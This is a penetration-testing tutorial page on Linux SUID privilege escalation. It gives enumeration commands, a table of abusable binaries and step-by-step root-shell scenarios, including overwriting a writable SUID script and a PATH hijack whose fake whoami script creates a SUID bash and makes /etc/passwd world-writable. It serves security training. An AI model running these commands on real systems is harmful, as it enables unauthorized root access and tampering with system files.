# SUID Privilege Escalation

SUID (Set User ID) privilege escalation is a common technique used by attackers to gain elevated privileges—often root—on Linux systems. SUID files run with the privileges of the file owner, rather than the user who started them. If insecure or misconfigured binaries have the SUID bit set, they can be exploited for privilege escalation.

SUID (Set User ID) files run with the permissions of the file owner (often root). Vulnerable or misconfigured SUID executables can let attackers escalate privileges.

## What Is SUID?

- The SUID bit allows users to execute a file with the permissions of the file owner, commonly root.

- Example: When a user runs a SUID executable owned by root, that process runs with root privileges, potentially allowing access to restricted files or system functions

### How Attackers Exploit SUID

1. **Enumeration:**

 - Find SUID binaries using:

```bash
find / -perm -4000 -type f 2>/dev/null
```

 - Attackers focus on uncommon or custom binaries, and known vulnerable SUID programs.

2. **Analysis:**

- Analyze what each SUID binary does and whether it can be abused. Common targets include `bash`, `env`, `python`, and utilities that allow arbitrary command execution.
- Search for writable or misconfigured SUID files with commands like:

```bash
find / -perm -4000 -type f -ls 2>/dev/null
```

3. **Exploitation:**
- Replace or hijack writable SUID binaries/scripts to execute arbitrary commands as root.[^1][^2]
- Abuse certain SUID programs to spawn a root shell. Example:
- If `/usr/bin/bash` has SUID, running `bash -p` provides a root shell.[^2]
- Leverage environment/PATH manipulation if a SUID binary calls other programs unsafely.

### Examples of Exploitable SUID Programs

| SUID Program | Potential Exploit Method |
| :-- | :-- |
| /usr/bin/bash | `bash -p` for root shell |
| /usr/bin/python | Run commands as root via scripts |
| /usr/bin/env | Execute arbitrary binaries |
| /usr/bin/find | Execute shell with elevated rights |
| /usr/bin/tee | Write to system files as root |


## Steps to Identify and Exploit SUID Files

### Find SUID Files

Use these commands to list SUID binaries:

```bash
find / -type f -perm -u=s 2>/dev/null
```

```bash
find / -type f -perm -u=rws 2>/dev/null
```

### Analyze SUID Files

- Check each file's purpose and permissions.
- Example for setting SUID:

```bash
ls -lh /usr/bin/vim
```

```bash
chmod 4755 /usr/bin/vim
```
- Find writable SUID files:

```bash
find / -type f -perm -u=rws,o=rw 2>/dev/null
```

### Exploitation Scenario

```bash
vim /usr/local/bin/runme.sh
```

```bash
#!/bin/bash
echo $USER
```

```bash
chmod 4777 /usr/local/bin/runme.sh
```

**If SUID binary is writable:**

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /usr/local/bin/runme.sh
```

```bash
/usr/local/bin/runme.sh
```

```bash
/tmp/bash -p
```

### Useful Binaries (GTFOBins)

- /usr/bin/zip  

```bash
ls -lh /usr/bin/zip
```

```bash
chmod 4755 /usr/bin/zip
```

- /usr/bin/unzip

```bash
ls -lh /usr/bin/unzip
```

```bash
chmod 4755 /usr/bin/unzip
```

- /usr/bin/file

```bash
ls -lh /usr/bin/file
```

```bash
chmod 4755 /usr/bin/file
```

- /usr/bin/dd

```bash
ls -lh /usr/bin/dd
```

```bash
chmod 4755 /usr/bin/dd
```

- /usr/bin/cut

```bash
ls -lh /usr/bin/cut
```

```bash
chmod 4755 /usr/bin/cut
```
- /usr/bin/base64

```bash
ls -lh /usr/bin/base64
```

```bash
chmod 4755 /usr/bin/base64
```

- /usr/bin/wc

```bash
ls -lh /usr/bin/wc
```

```bash
chmod 4755 /usr/bin/wc
```

- /usr/bin/dig

```bash
ls -lh /usr/bin/dig
```

```bash
chmod 4755 /usr/bin/dig
```

- /usr/sbin/ss

```bash
ls -lh /usr/sbin/ss
```

```bash
chmod 4755 /usr/sbin/ss
```

- /usr/bin/tee

```bash
ls -lh /usr/bin/tee
```

```bash
chmod 4755 /usr/bin/tee
```

Find exploitation techniques: [GTFOBins](https://gtfobins.github.io/)

### Custom SUID Exploit Example

- Create and compile a root shell binary:

```bash
vim /opt/user_hello.c
```

```c
int main(void) {
setgid(0);
setuid(0);
system("whoami");
}
```

```bash
gcc user_hello.c -o user_hello
```

```bash
chmod 4755 user_hello
```

```bash
/opt/user_hello
```

```bash
strings /opt/user_hello
```

- Manipulate PATH:

```bash
echo $PATH
```

```bash
export PATH=/tmp:$PATH
```

```bash
export PATH=/home/armour/.local/bin:$PATH
```

- Write a fake `whoami` script:

```bash
vim /tmp/whoami
```

```bash
#!/bin/bash
cp /usr/bin/bash /tmp/bash
chmod 4777 /tmp/bash
chmod 777 /etc/passwd
```

- Make it executable and rerun:

```bash
chmod +x /tmp/whoami
```

```bash
/opt/user_hello
```

```bash
/tmp/bash -p
```

## Related
- [Linux Privilege Escalation](../../README.md) — parent MOC for all Linux privesc techniques
- [Finding and Reviewing SUID SGID](../Finding-and-Reviewing-SUID-SGID.md) — discovery step: how to locate exploitable SUID/SGID binaries before attempting escalation
- [LD_PRELOAD Privilege Escalation via Misconfigured sudo](../../SUDO-Privilege-Escalation/LD_PRELOAD-Privilege-Escalation-via-Misconfigured-sudo.md) — dynamic-linker injection (note: SUID binaries ignore `LD_PRELOAD`; the real vector is sudo `env_keep`)
- [Linux Capabilities](../../Linux-Capabilities.md) — related mechanism: fine-grained capability bits as an alternative to SUID
- [Sudo Privilege Escalation](../../SUDO-Privilege-Escalation/Sudo-Privilege-Escalation.md) — complementary privesc path when no exploitable SUID binaries are available
